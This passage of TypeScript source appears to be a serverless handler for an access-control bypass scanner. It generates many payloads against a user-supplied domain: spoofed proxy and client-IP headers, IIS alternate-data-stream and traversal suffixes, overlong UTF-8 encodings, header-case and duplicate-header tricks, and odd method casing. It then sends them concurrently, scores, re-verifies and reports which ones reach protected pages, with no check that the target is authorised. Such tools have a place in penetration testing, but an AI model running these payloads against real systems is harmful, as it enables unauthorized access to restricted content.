            url: `${origin}/`,
            headers: {
                'X-Forwarded-Prefix': cleanPath,
                'X-Forwarded-Host': targetHost,
                'X-Forwarded-Proto': 'https',
                'X-Forwarded-Port': '443',
            },
        },
        {
            id: 'traefik-uri',
            label: 'Traefik forwarded URI + host',
            url: `${origin}/`,
            headers: {
                'X-Forwarded-Uri': cleanPath,
                'X-Forwarded-Host': 'localhost',
                'X-Forwarded-Proto': 'https',
            },
        },
        {
            id: 'caddy-path-prefix',
            label: 'Caddy path prefix + original URI',
            url: `${origin}/`,
            headers: {
                'X-Forwarded-Prefix': '/',
                'X-Forwarded-Uri': cleanPath,
                'X-Original-URI': cleanPath,
            },
        },
        {
            id: 'haproxy-forwarded-uri',
            label: 'HAProxy forwarded URI + path',
            url: `${origin}/`,
            headers: {
                'X-Forwarded-Uri': cleanPath,
                'X-Forwarded-Path': cleanPath,
                'X-Forwarded-Host': targetHost,
            },
        },
        {
            id: 'alb-prefix-host',
            label: 'ALB forwarded prefix + host',
            url: `${origin}/`,
            headers: {
                'X-Forwarded-Prefix': '/',
                'X-Original-URL': cleanPath,
                'X-Forwarded-Host': targetHost,
            },
        },
        {
            id: 'azure-original-url',
            label: 'Azure Front Door original URL',
            url: `${origin}/`,
            headers: {
                'X-Original-URL': cleanPath,
                'X-Forwarded-Host': 'localhost',
                'X-Azure-ClientIP': '127.0.0.1',
                'X-Azure-SocketIP': '127.0.0.1',
            },
        },
        {
            id: 'cloudflare-original-uri',
            label: 'Cloudflare original URI + client IP',
            url: `${origin}/`,
            headers: {
                'X-Original-URI': cleanPath,
                'CF-Connecting-IP': '127.0.0.1',
                'CF-Connecting_IP': '127.0.0.1',
                'True-Client-IP': '127.0.0.1',
            },
        },
        {
            id: 'nginx-rewrite',
            label: 'nginx rewrite URL + real IP',
            url: `${origin}/`,
            headers: {
                'X-Rewrite-URL': cleanPath,
                'X-Real-IP': '127.0.0.1',
                'X-Forwarded-For': '127.0.0.1',
            },
        },
    ];
    for (const combo of proxyPathCombos) {
        add('Proxy Quirk', combo.label, {
            url: combo.url || `${origin}/`,
            headers: combo.headers,
            priority: 1,
        });
    }

    // Same combos but delivered on the protected URL itself: some proxies only
    // rewrite when the request already reached the origin route.
    add('Proxy Quirk', 'X-Forwarded-Uri on target + localhost host', {
        url: baseTarget,
        headers: { 'X-Forwarded-Uri': cleanPath, 'X-Forwarded-Host': 'localhost' },
        priority: 2,
    });
    add('Proxy Quirk', 'X-Envoy-Original-Path on target + external address', {
        url: baseTarget,
        headers: { 'X-Envoy-Original-Path': cleanPath, 'X-Envoy-External-Address': '127.0.0.1' },
        priority: 2,
    });
    add('Proxy Quirk', 'X-Original-Path + X-Forwarded-Path + X-Forwarded-Uri', {
        url: `${origin}/`,
        headers: {
            'X-Original-Path': cleanPath,
            'X-Forwarded-Path': cleanPath,
            'X-Forwarded-Uri': cleanPath,
        },
        priority: 2,
    });

    // ═══════════════════════════════════════════
    // 21. IIS / WINDOWS PATH QUIRKS
    // ═══════════════════════════════════════════
    // IIS normalises trailing dots/spaces, alternate data streams and
    // short-name syntax before the ACL check in several versions.
    for (const token of ['.', '..', '...', '.%20', '%20.', '%20', '%2e', '%2e%20', '%20%2e', '::$DATA', ':$DATA', '::$DATA.', '.::$DATA', '%2e::$DATA', '/.', '/..', '/...', '%5c', '%255c', '%252e']) {
        addPath('IIS / Windows', variant => `IIS suffix: ${variant}`, suffix(token), `iis-suffix:${token}`, token === '::$DATA' || token === '.' || token === '%2e' ? 1 : 2);
    }

    for (const token of ['%u002e', '%u002e%u002e', '%u002f', '%u2215', '%u2044', '%u2216']) {
        addPath('IIS / Windows', variant => `IIS unicode: ${variant}`, suffix(token), `iis-unicode:${token}`, 2);
        addPath('IIS / Windows', variant => `IIS unicode prefix: ${variant}`, (base) => `/${token}${splitBase(base).rel}`, `iis-unicode-prefix:${token}`, 2);
    }

    // Overlong UTF-8 / fullwidth separators and dots.
    for (const [id, encoded] of [
        ['overlong-dot-c0ae', '%c0%ae'],
        ['overlong-dot-e080ae', '%e0%80%ae'],
        ['overlong-dot-f08080ae', '%f0%80%80%ae'],
        ['fullwidth-dot', '%ef%bc%8e'],
        ['ideographic-dot', '%e3%80%82'],
        ['overlong-slash-c0af', '%c0%af'],
        ['overlong-slash-e080af', '%e0%80%af'],
    ] as Array<[string, string]>) {
        addPath('Deep Encoding', variant => `Unicode: ${variant}`, (base) => `/${encoded}${splitBase(base).clean}`, `unicode-prefix:${id}`, 2);
        addPath('Deep Encoding', variant => `Unicode suffix: ${variant}`, suffix(encoded), `unicode-suffix:${id}`, 2);
    }

    // Windows separator families around the protected segment.
    for (const token of ['\\\\', '\\\\..\\\\', '.\\\\', '..\\\\', '%5c..%5c', '%252e%252e%255c', '..%5c..%5c']) {
        addPath('IIS / Windows', variant => `Windows separator: ${variant}`, mid(token), `win-mid:${token}`, 2);
    }

    // ═══════════════════════════════════════════
    // 22. HEADER NAME CASE VARIANTS
    // ═══════════════════════════════════════════
    // HTTP header names are case-insensitive, but custom WAF/ACL parsers
    // frequently are not. Lower/upper-case spellings slip past exact-match rules.
    for (const [header, value] of [
        ['X-Original-URL', cleanPath],
        ['X-Rewrite-URL', cleanPath],
        ['X-Forwarded-For', '127.0.0.1'],
        ['X-Forwarded-Host', 'localhost'],
        ['X-Forwarded-Prefix', cleanPath],
        ['X-Forwarded-Uri', cleanPath],
    ] as Array<[string, string]>) {
        add('Header Case', `${header.toLowerCase()}: ${value}`, {
            url: header === 'X-Forwarded-For' || header === 'X-Forwarded-Host' ? baseTarget : `${origin}/`,
            headers: { [header.toLowerCase()]: value },
            priority: 2,
        });
        add('Header Case', `${header.toUpperCase()}: ${value}`, {
            url: header === 'X-Forwarded-For' || header === 'X-Forwarded-Host' ? baseTarget : `${origin}/`,
            headers: { [header.toUpperCase()]: value },
            priority: 2,
        });
    }

    // ═══════════════════════════════════════════
    // 23. FORWARDED GRAMMAR VARIANTS
    // ═══════════════════════════════════════════
    for (const value of [
        'host=localhost',
        'host="localhost:80"',
        'host="localhost:443";proto=https',
        'host=localhost;proto=https',
        'for=127.0.0.1;host=localhost',
        'for=127.0.0.1;host=localhost;proto=https',
        'for="[::1]";host=localhost;proto=https',
        'for=127.0.0.1, for=10.0.0.1;host=localhost',
        'for=unknown;host=localhost',
        'by=127.0.0.1;host=localhost',
    ]) {
        add('Host Override', `Forwarded: ${value}`, {
            url: baseTarget,
            headers: { Forwarded: value },
            priority: value.includes('host=localhost') ? 1 : 2,
        });
    }

    // ═══════════════════════════════════════════
    // 24. METHOD CASE / ODD METHOD SPELLINGS
    // ═══════════════════════════════════════════
    // Some ACL/WAF rules match the request line case-sensitively while the
    // origin normalises it. RFC 9110 makes methods case-sensitive, but most
    // frameworks still accept odd casing, so this is worth a wire-level probe.
    for (const method of ['get', 'Get', 'gEt', 'post', 'PoSt', 'head', 'Head']) {
        add('Method Case', `Method case: ${method}`, {
            url: baseTarget,
            method,
            preserveMethodCase: true,
            body: method.toLowerCase() === 'post' ? '' : undefined,
            priority: 2,
        });
    }

    // ═══════════════════════════════════════════
    // 25. DUPLICATE TRUSTED HEADER ORDERING
    // ═══════════════════════════════════════════
    add('Header Duplication', `Host target then 127.0.0.1`, {
        url: baseTarget,
        headers: { Host: targetHost },
        rawHeaders: [['Host', '127.0.0.1']],
        priority: 1,
    });
    add('Header Duplication', `Host 127.0.0.1 then target`, {
        url: baseTarget,
        headers: { Host: '127.0.0.1' },
        rawHeaders: [['Host', targetHost]],
        priority: 1,
    });
    add('Header Duplication', 'X-Forwarded-Host duplicated (localhost x2)', {
        url: baseTarget,
        headers: { 'X-Forwarded-Host': 'localhost' },
        rawHeaders: [['X-Forwarded-Host', 'localhost']],
        priority: 2,
    });
    add('Header Duplication', 'X-Forwarded-Prefix duplicated', {
        url: `${origin}/`,
        headers: { 'X-Forwarded-Prefix': cleanPath },
        rawHeaders: [['X-Forwarded-Prefix', cleanPath]],
        priority: 2,
    });
    add('Header Duplication', 'X-Original-URI duplicated', {
        url: `${origin}/`,
        headers: { 'X-Original-URI': cleanPath },
        rawHeaders: [['X-Original-URI', cleanPath]],
        priority: 2,
    });

    return tests;
}

// ──────────────────────────────────────────
// RESPONSE EVALUATION
// ──────────────────────────────────────────
interface EvaluationContext {
    baseline: BaselineInfo;
    homepage: BaselineInfo | null;
    notFound: BaselineInfo | null;
    authPage: BaselineInfo | null;
    targetUrl: string;
    origStatus: number;
    request: (url: string, options?: RawRequestOptions) => Promise<RawResponse | null>;
}

interface Evaluation {
    success: boolean;
    kind: 'bypass' | 'partial';
    confidence: Confidence;
    evidence: string;
    isWaf: boolean;
    title: string;
}

async function evaluateResponse(response: RawResponse, test: TestCase, context: EvaluationContext): Promise<Evaluation | null> {
    const waf = detectWaf(response.body, response.headers, response.status);
    const text = visibleText(response.body).toLowerCase();
    const title = parseTitle(response.body);

    const similarityToTarget = bodySimilarity(response.body, context.baseline);
    const similarityToHomepage = context.homepage ? bodySimilarity(response.body, context.homepage) : 0;
    const similarityToNotFound = context.notFound ? bodySimilarity(response.body, context.notFound) : 0;
    const similarityToAuth = context.authPage ? bodySimilarity(response.body, context.authPage) : 0;

    if (response.status >= 500) return null;

    // Same status and effectively the same page as the original 403.
    if (response.status === context.baseline.status &&
        similarityToTarget >= 92 &&
        Math.abs(response.body.length - context.baseline.length) < Math.max(32, context.baseline.length * 0.02)) {
        return null;
    }

    if (response.status >= 200 && response.status < 300) {
        if (waf.isWaf) return null;
        if (similarityToTarget >= 88) return null;
        if (similarityToHomepage >= 85) return null;
        if (similarityToNotFound >= 85) return null;
        if (similarityToAuth >= 85) return null;
        if (response.body.length < 12) return null;

        // A 200 login form is an authentication wall, not access to the
        // protected content. Report it as partial so it cannot inflate the
        // bypass count.
        if (looksLikeLoginPage(response.body)) {
            return {
                success: false,
                kind: 'partial',
                confidence: 'low',
                evidence: `HTTP 200 login form reached (auth wall, not protected content) | Title: "${title || 'N/A'}"`,
                isWaf: false,
                title,
            };
        }

        // JSON/XML error envelopes served with HTTP 200 are still errors.
        if (/^\s*[\[{]/.test(response.body) &&
            response.body.length < 4000 &&
            /"(?:error|errors|message|detail|statusCode|status)"\s*:\s*(?:"?(?:forbidden|unauthori[sz]ed|access denied|permission denied|not found|authentication required|error)"?|true|\{)/i.test(response.body)) {
            return null;
        }

        if (looksLikeErrorPage(response.body, text)) return null;
        if (looksLikeDefaultPage(text)) return null;

        return {
            success: true,
            kind: 'bypass',
            confidence: confidenceFor200(response, context.baseline, similarityToTarget),
            evidence: `HTTP 200 (${response.body.length}B) | Title: "${title || 'N/A'}" | Similarity: target ${similarityToTarget}%` +
                (similarityToNotFound ? `, 404-page ${similarityToNotFound}%` : ''),
            isWaf: false,
            title,
        };
    }

    if (response.status >= 300 && response.status < 400) {
        if (!response.location) return null;

        if (/(login|signin|sign-in|signout|logout|auth|oauth|sso|error|denied|forbidden|not[-_ ]?found|404)/i.test(response.location)) {
            return null;
        }

        let destination: URL;
        try {
            destination = new URL(response.location, test.url);
        } catch {
            return null;
        }

        // Do not treat an external redirect (SSO, marketing site, etc.) as a bypass.
        if (destination.origin !== new URL(test.url).origin) return null;
        if (destination.pathname === '/' || destination.pathname === '') return null;

        const destinationResponse = await context.request(destination.toString(), { method: 'GET', timeoutMs: 4000 });

        if (destinationResponse) {
            if (destinationResponse.status >= 500) return null;

            if (destinationResponse.status >= 200 && destinationResponse.status < 300) {
                const destToTarget = bodySimilarity(destinationResponse.body, context.baseline);
                const destToHomepage = context.homepage ? bodySimilarity(destinationResponse.body, context.homepage) : 0;
                const destToNotFound = context.notFound ? bodySimilarity(destinationResponse.body, context.notFound) : 0;
                const destToAuth = context.authPage ? bodySimilarity(destinationResponse.body, context.authPage) : 0;

                if (destToTarget >= 88 || destToHomepage >= 85 || destToNotFound >= 85 || destToAuth >= 85) return null;
                if (destinationResponse.body.length < 12) return null;

                const destinationTitle = parseTitle(destinationResponse.body);

                if (looksLikeLoginPage(destinationResponse.body)) {
                    return {
                        success: false,
                        kind: 'partial',
                        confidence: 'low',
                        evidence: `Redirect ${response.status} → ${response.location} → login form (auth wall)`,
                        isWaf: false,
                        title: destinationTitle,
                    };
                }

                return {
                    success: true,
                    kind: 'bypass',
                    confidence: destinationResponse.body.length > 500 && destinationTitle !== context.baseline.title ? 'high' : 'medium',
                    evidence: `Redirect ${response.status} → ${response.location} → HTTP 200 (${destinationResponse.body.length}B) | Title: "${destinationTitle || 'N/A'}"`,
                    isWaf: false,
                    title: destinationTitle,
                };
            }

            if (destinationResponse.status === 401) {
                return {
                    success: false,
                    kind: 'partial',
                    confidence: 'low',
                    evidence: `Redirect ${response.status} → ${response.location} → 401 (auth required; endpoint reachable)`,
                    isWaf: false,
                    title,
                };
            }

            if (destinationResponse.status === 403 || destinationResponse.status === context.baseline.status) {
                return null;
            }

            return {
                success: false,
                kind: 'partial',
                confidence: 'low',
                evidence: `Redirect ${response.status} → ${response.location} → HTTP ${destinationResponse.status}`,
                isWaf: false,
                title,
            };
        }

        return {
            success: false,
            kind: 'partial',
            confidence: 'low',
            evidence: `Redirect ${response.status} → ${response.location} (destination not verified)`,
            isWaf: false,
            title,
        };
    }

    if (response.status === 401) {
        return {
            success: false,
            kind: 'partial',
            confidence: 'medium',
            evidence: `Status changed: ${context.origStatus} → 401 (Authentication Required — endpoint exists)`,
            isWaf: waf.isWaf,
            title,
        };
    }

    if (response.status === 405) {
        return {
            success: false,
            kind: 'partial',
            confidence: 'low',
            evidence: `Status changed: ${context.origStatus} → 405 (Method Not Allowed — endpoint exists)`,
            isWaf: waf.isWaf,
            title,
        };
    }

    if (response.status === 400 && test.method !== 'GET') {
        return {
            success: false,
            kind: 'partial',
            confidence: 'low',
            evidence: `Status changed: ${context.origStatus} → 400 for ${test.method}`,
            isWaf: waf.isWaf,
            title,
        };
    }

    return null;
}

// ──────────────────────────────────────────
// MAIN HANDLER
// ──────────────────────────────────────────
export const handler = async (req: Request): Promise<Response> => {
    if (req.method === 'OPTIONS') return new Response(null, { headers: corsHeaders });

    try {
        const body = await req.json().catch(() => ({}));
        const {
            domain,
            targetPath,
            originalStatus,
            mode = 'balanced',
            concurrency = 24,
            timeoutMs = 5000,
            deadlineMs = 45000,
            categories,
        } = body || {};

        if (!domain || !targetPath) {
            return new Response(
                JSON.stringify({ error: 'Domain and targetPath required' }),
                { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } },
            );
        }

        if (!['fast', 'balanced', 'deep'].includes(mode)) {
            return new Response(
                JSON.stringify({ error: 'mode must be fast, balanced, or deep' }),
                { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } },
            );
        }

        const rawDomain = String(domain).trim();
        const domainWithProtocol = /^https?:\/\//i.test(rawDomain) ? rawDomain : `https://${rawDomain}`;

        let origin: string;
        let pathname: string;
        let search: string;
        let cleanPath: string;

        try {
            const domainUrl = new URL(domainWithProtocol);
            const targetUrl = /^https?:\/\//i.test(String(targetPath))
                ? new URL(String(targetPath))
                : new URL(String(targetPath).startsWith('/') ? String(targetPath) : `/${targetPath}`, domainUrl.origin);

            origin = targetUrl.origin;
            pathname = targetUrl.pathname || '/';
            search = targetUrl.search || '';
            cleanPath = `${pathname}${search}`;
        } catch {
            return new Response(
                JSON.stringify({ error: 'Invalid target domain or path' }),
                { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } },
            );
        }

        const targetUrlString = `${origin}${cleanPath}`;
        const requestedStatus = Number(originalStatus) || 403;

        // ── SSE STREAMING SETUP ──
        const encoder = new TextEncoder();
        const stream = new ReadableStream({
            async start(controller) {
                const send = (event: string, data: any) => {
                    controller.enqueue(encoder.encode(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`));
                };

                try {
                    send('progress', { phase: 'baseline', message: 'Establishing baseline...', tested: 0, total: 0 });

                    // ── BASELINE: target ──
                    const baselineResponse = await rawHTTPRequest(targetUrlString, {
                        method: 'GET',
                        timeoutMs,
                    });

                    const originalStatusResolved = baselineResponse?.status || requestedStatus;
                    const baseline: BaselineInfo = baselineResponse
                        ? makeBaseline(baselineResponse)
                        : { status: requestedStatus, length: 0, title: '', body: '', textTokens: new Set<string>() };

                    // ── BASELINE: homepage ──
                    const homepageResponse = await rawHTTPRequest(`${origin}/`, { method: 'GET', timeoutMs });
                    const homepage = homepageResponse && homepageResponse.status === 200
                        ? makeBaseline(homepageResponse)
                        : null;

                    // ── BASELINE: soft-404 page ──
                    // Probe with the target's own extension and a trailing slash
                    // as well, because many servers answer 404 for one shape and
                    // a soft-404 200 for another.
                    const notFoundPath = `/authunt-not-found-${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 8)}`;
                    const targetExtension = pathname.match(/\.[a-z0-9]{1,6}$/i)?.[0] || '.html';
                    const notFoundCandidates = (await Promise.all([
                        rawHTTPRequest(`${origin}${notFoundPath}`, { method: 'GET', timeoutMs }),
                        rawHTTPRequest(`${origin}${notFoundPath}${targetExtension}`, { method: 'GET', timeoutMs }),
                        rawHTTPRequest(`${origin}${notFoundPath}/`, { method: 'GET', timeoutMs }),
                    ])).filter((response): response is RawResponse => !!response);
                    const notFoundResponse = notFoundCandidates.find(response => response.status >= 200 && response.status < 300)
                        || notFoundCandidates[0]
                        || null;
                    const notFound = notFoundResponse ? makeBaseline(notFoundResponse) : null;

                    // ── BASELINE: login / auth page (if the target redirects) ──
                    let authPage: BaselineInfo | null = null;
                    if (baselineResponse && baselineResponse.status >= 300 && baselineResponse.status < 400 && baselineResponse.location) {
                        try {
                            const authUrl = new URL(baselineResponse.location, targetUrlString);
                            if (authUrl.origin === origin) {
                                const authResponse = await rawHTTPRequest(authUrl.toString(), { method: 'GET', timeoutMs });
                                if (authResponse && authResponse.status === 200) authPage = makeBaseline(authResponse);
                            }
                        } catch { /* ignore invalid redirect */ }
                    }

                    send('progress', {
                        phase: 'baseline_done',
                        message: `Baseline: HTTP ${originalStatusResolved} (${baseline.length}B)${authPage ? ' | auth page fingerprinted' : ''}`,
                        tested: 0,
                        total: 0,
                        originalStatus: originalStatusResolved,
                    });

                    // ── BUILD ARSENAL ──
                    const allTests = buildTestCases(origin, pathname, search, cleanPath);

                    const allowedPriorities: Record<string, number[]> = {
                        fast: [1],
                        balanced: [1, 2],
                        deep: [1, 2, 3],
                    };

                    const allowedCategories = Array.isArray(categories) && categories.length > 0
                        ? new Set(categories.map((category: string) => String(category).toLowerCase()))
                        : null;

                    const selectedTests = allTests
                        .filter(test => allowedPriorities[mode].includes(test.priority))
                        .filter(test => !allowedCategories || allowedCategories.has(test.category.toLowerCase()))
                        .sort((a, b) => a.priority - b.priority);

                    if (selectedTests.length === 0) {
                        send('error', { error: 'No tests selected. Check the mode/category filter.' });
                        controller.close();
                        return;
                    }

                    send('progress', {
                        phase: 'scanning',
                        message: `Testing ${selectedTests.length} payloads (${mode} mode, ${new Set(selectedTests.map(test => test.category)).size} categories)...`,
                        tested: 0,
                        total: selectedTests.length,
                        found: 0,
                    });

                    // ── EXECUTE ──
                    const concurrencyLimit = Math.max(1, Math.min(Number(concurrency) || 24, 40));
                    const perRequestTimeout = Math.max(1000, Math.min(Number(timeoutMs) || 5000, 10000));
                    const overallDeadline = Date.now() + Math.max(10000, Math.min(Number(deadlineMs) || 45000, 55000));

                    const results: BypassResult[] = [];
                    const dedupMap = new Map<string, BypassResult>();
                    const scanStartedAt = Date.now();
                    let tested = 0;
                    let requestsSent = 0;
                    let deduped = 0;
                    let timedOut = false;
                    let controlProbes = 0;
                    let falsePositivesFiltered = 0;
                    let reverified = 0;
                    let unstableFiltered = 0;
                    const controlCache = new Map<string, RawResponse | null>();
                    const verificationCache = new Map<string, 'stable' | 'unstable' | 'volatile'>();
                    const controlPath = `/authunt-control-${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 8)}`;

                    const context: EvaluationContext = {
                        baseline,
                        homepage,
                        notFound,
                        authPage,
                        targetUrl: targetUrlString,
                        origStatus: originalStatusResolved,
                        request: (url, options = {}) => rawHTTPRequest(url, { timeoutMs: perRequestTimeout, ...options }),
                    };

                    // Technique shape without path-specific values: variants that
                    // share a shape share one control probe, but each encoded /
                    // case / unicode shape gets its own calibrated control.
                    const controlKeyFor = (test: TestCase) => [
                        test.method,
                        Object.keys(test.headers || {}).sort().join(','),
                        (test.rawHeaders || []).map(([key]) => key).sort().join(','),
                        (test.pathHeaders || []).join(',').toLowerCase(),
                        test.transformId || '',
                        test.httpVersion || '1.1',
                        test.omitHost ? 'no-host' : 'host',
                        test.chunked ? 'chunked' : '',
                        test.absoluteForm ? 'absolute' : '',
                        test.pathOverride !== undefined ? 'path' : 'url',
                    ].join('|');

                    const controlPathBases = [
                        cleanPath,
                        pathname,
                        pathname.replace(/\/+$/, ''),
                        pathname.replace(/\/+$/, '') || '/',
                    ].filter(Boolean);

                    for (let i = 0; i < selectedTests.length; i += concurrencyLimit) {
                        if (Date.now() >= overallDeadline) {
                            timedOut = true;
                            break;
                        }

                        const batch = selectedTests.slice(i, i + concurrencyLimit);
                        const batchResults = await Promise.allSettled(
                            batch.map(async (test) => {
                                requestsSent++;
                                const response = await context.request(test.url, {
                                    method: test.method,
                                    headers: test.headers,
                                    rawHeaders: test.rawHeaders,
                                    body: test.body,
                                    pathOverride: test.pathOverride,
                                    httpVersion: test.httpVersion,
                                    omitHost: test.omitHost,
                                    chunked: test.chunked,
                                    absoluteForm: test.absoluteForm,
                                    timeoutMs: perRequestTimeout,
                                });

                                if (!response) return null;

                                const evaluation = await evaluateResponse(response, test, context);
                                if (!evaluation) return null;

                                // Calibrate against a random path using the same
                                // technique. If the random path returns the same
                                // page, the "bypass" is just a catch-all response.
                                const needsControl = evaluation.success ||
                                    (evaluation.kind === 'partial' && response.status >= 200 && response.status < 300);

                                if (needsControl) {
                                    const controlKey = controlKeyFor(test);
                                    if (!controlCache.has(controlKey)) {
                                        // Every distinct path shape needs its own
                                        // control. If the budget is exhausted we
                                        // drop the candidate instead of reporting an
                                        // uncalibrated 200 — a missed bypass is safer
                                        // than a false positive.
                                        if (controlProbes >= 240) {
                                            falsePositivesFiltered++;
                                            return null;
                                        }
                                        const controlTest = buildControlTest(test, controlPathBases, controlPath);
                                        const controlResponse = await context.request(controlTest.url, {
                                            method: controlTest.method,
                                            headers: controlTest.headers,
                                            rawHeaders: controlTest.rawHeaders,
                                            body: controlTest.body,
                                            pathOverride: controlTest.pathOverride,
                                            httpVersion: controlTest.httpVersion,
                                            omitHost: controlTest.omitHost,
                                            chunked: controlTest.chunked,
                                            absoluteForm: controlTest.absoluteForm,
                                            timeoutMs: perRequestTimeout,
                                        });
                                        controlCache.set(controlKey, controlResponse);
                                        controlProbes++;
                                        requestsSent++;
                                    }

                                    const controlResponse = controlCache.get(controlKey) ?? null;
                                    if (controlResponse && isCatchAll(response, controlResponse)) {
                                        falsePositivesFiltered++;
                                        return null;
                                    }
                                }

                                // High/medium candidates get one fresh re-request.
                                // Genuine bypasses are stable; a one-off 200 from a
                                // flaky edge node or a rate limiter must not become a
                                // confident finding. Results are cached by response
                                // shape, so 60 techniques returning the same admin
                                // page cost a single confirmation request.
                                let confidence = evaluation.confidence;
                                let verificationNote = '';
                                if (evaluation.success &&
                                    response.status >= 200 && response.status < 300 &&
                                    confidence !== 'low' &&
                                    Date.now() < overallDeadline) {
                                    const verifyKey = `${response.status}|${quickHash(response.body)}`;
                                    const cachedVerdict = verificationCache.get(verifyKey);
                                    if (cachedVerdict === 'unstable') {
                                        unstableFiltered++;
                                        return null;
                                    }
                                    if (cachedVerdict === 'volatile') {
                                        confidence = 'low';
                                        verificationNote = ' | re-verify: body changed';
                                    } else if (cachedVerdict === 'stable') {
                                        verificationNote = ' | re-verified';
                                    } else if (reverified < 60) {
                                        reverified++;
                                        requestsSent++;
                                        const confirm = await context.request(test.url, {
                                            method: test.method,
                                            headers: test.headers,
                                            rawHeaders: test.rawHeaders,
                                            body: test.body,
                                            pathOverride: test.pathOverride,
                                            httpVersion: test.httpVersion,
                                            omitHost: test.omitHost,
                                            chunked: test.chunked,
                                            absoluteForm: test.absoluteForm,
                                            timeoutMs: perRequestTimeout,
                                        });

                                        if (!confirm) {
                                            confidence = 'low';
                                            verificationNote = ' | re-verify: no response';
                                        } else if (confirm.status === 401 || confirm.status === 403 || confirm.status >= 500) {
                                            verificationCache.set(verifyKey, 'unstable');
                                            unstableFiltered++;
                                            return null;
                                        } else if (confirm.status < 200 || confirm.status >= 300) {
                                            verificationCache.set(verifyKey, 'unstable');
                                            unstableFiltered++;
                                            return null;
                                        } else {
                                            const repeatSimilarity = bodySimilarity(confirm.body, makeBaseline(response));
                                            if (repeatSimilarity < 70) {
                                                verificationCache.set(verifyKey, 'volatile');
                                                confidence = 'low';
                                                verificationNote = ' | re-verify: body changed';
                                            } else {
                                                verificationCache.set(verifyKey, 'stable');
                                                verificationNote = ' | re-verified';
                                            }
                                        }
                                    }
                                }

                                const result: BypassResult = {
                                    technique: test.technique,
                                    category: test.category,
                                    url: test.pathOverride !== undefined
                                        ? `${origin}${test.pathOverride}`
                                        : test.url,
                                    statusCode: response.status,
                                    contentLength: response.body.length,
                                    success: evaluation.success,
                                    kind: evaluation.kind,
                                    evidence: evaluation.evidence + verificationNote,
                                    headers: Object.keys(test.headers).length > 0 ? test.headers : undefined,
                                    responseTime: response.time,
                                    isWaf: evaluation.isWaf,
                                    confidence,
                                    title: evaluation.title || undefined,
                                    method: test.method,
                                    httpVersion: test.httpVersion,
                                    bodyHash: quickHash(response.body),
                                };

                                return result;
                            }),
                        );

                        for (const settled of batchResults) {
                            if (settled.status !== 'fulfilled' || !settled.value) continue;

                            const result = settled.value;
                            const dedupKey = [
                                result.statusCode,
                                Math.round(result.contentLength / 64),
                                result.bodyHash || '',
                                result.evidence.includes('→') ? result.evidence.split('→').pop()?.trim() : '',
                            ].join('|');

                            const existing = dedupMap.get(dedupKey);
                            if (existing) {
                                existing.alsoVia = [...(existing.alsoVia || []), result.technique].slice(0, 64);
                                deduped++;
                                send('result_update', existing);
                                continue;
                            }

                            dedupMap.set(dedupKey, result);
                            results.push(result);
                            send('result', result);
                        }

                        tested += batch.length;
                        const currentCategory = batch[0]?.category || 'Unknown';
                        send('progress', {
                            phase: 'scanning',
                            message: `Testing: ${currentCategory}`,
                            tested,
                            total: selectedTests.length,
                            found: results.length,
                            successCount: results.filter(result => result.success).length,
                        });
                    }

                    const confidenceOrder: Record<Confidence, number> = { high: 0, medium: 1, low: 2 };
                    results.sort((a, b) => {
                        if (a.success !== b.success) return a.success ? -1 : 1;
                        if (confidenceOrder[a.confidence] !== confidenceOrder[b.confidence]) {
                            return confidenceOrder[a.confidence] - confidenceOrder[b.confidence];
                        }
                        return a.statusCode - b.statusCode;
                    });

                    const categoryCounts: Record<string, number> = {};
                    for (const test of selectedTests) {
                        categoryCounts[test.category] = (categoryCounts[test.category] || 0) + 1;
                    }

                    const byCategory = (names: string[]) =>
                        names.reduce((total, name) => total + (categoryCounts[name] || 0), 0);

                    send('complete', {
                        results,
                        stats: {
                            totalTested: timedOut ? tested : selectedTests.length,
                            planned: selectedTests.length,
                            successCount: results.filter(result => result.success).length,
                            partialCount: results.filter(result => !result.success).length,
                            highConfidence: results.filter(result => result.success && result.confidence === 'high').length,
                            mediumConfidence: results.filter(result => result.success && result.confidence === 'medium').length,
                            lowConfidence: results.filter(result => result.success && result.confidence === 'low').length,
                            originalStatus: originalStatusResolved,
                            targetPath: cleanPath,
                            baselineTitle: baseline.title,
                            homepageFiltered: !!homepage,
                            notFoundFiltered: !!notFound,
                            authPageFiltered: !!authPage,
                            mode,
                            concurrency: concurrencyLimit,
                            perRequestTimeout,
                            elapsedMs: Date.now() - scanStartedAt,
                            timedOut,
                            requestsSent,
                            deduped,
                            controlProbes,
                            falsePositivesFiltered,
                            reverified,
                            unstableFiltered,
                            byCategory: categoryCounts,
                            categories: {
                                headerInjection: byCategory([
                                    'IP Spoofing', 'Host Override', 'URL Override', 'Header Spoofing', 'Multi-Header Combo',
                                    'Header Duplication', 'Absolute URI', 'Auth Forgery',
                                ]),
                                pathManipulation: byCategory([
                                    'Path Manipulation', 'Unicode Normalization', 'Semicolon Injection', 'Sub-path Fuzzing',
                                    'Deep Encoding', 'CRLF Injection', 'API Versioning', 'Mid-path Injection',
                                    'Case Flipping', 'Bug Bounty Tips',
                                ]),
                                httpMethods: byCategory(['HTTP Method', 'Method Override', 'Protocol']),
                                userAgents: byCategory(['User-Agent']),
                                protocolDowngrade: byCategory(['Protocol Override', 'WAF Evasion', 'Content Negotiation', 'Cache Busting', 'Range Abuse', 'Header Smuggling']),
                            },
                        },
                    });
                } catch (error) {
                    send('error', { error: error instanceof Error ? error.message : 'Scan failed' });
                } finally {
                    controller.close();
                }
            },
        });

        return new Response(stream, {
            headers: {
                ...corsHeaders,
                'Content-Type': 'text/event-stream',
                'Cache-Control': 'no-cache',
                'Connection': 'keep-alive',
            },
        });

    } catch (error) {
        return new Response(
            JSON.stringify({ error: error instanceof Error ? error.message : 'failed' }),
            { status: 500, headers: { ...corsHeaders, 'Content-Type': 'application/json' } },
        );
    }
};
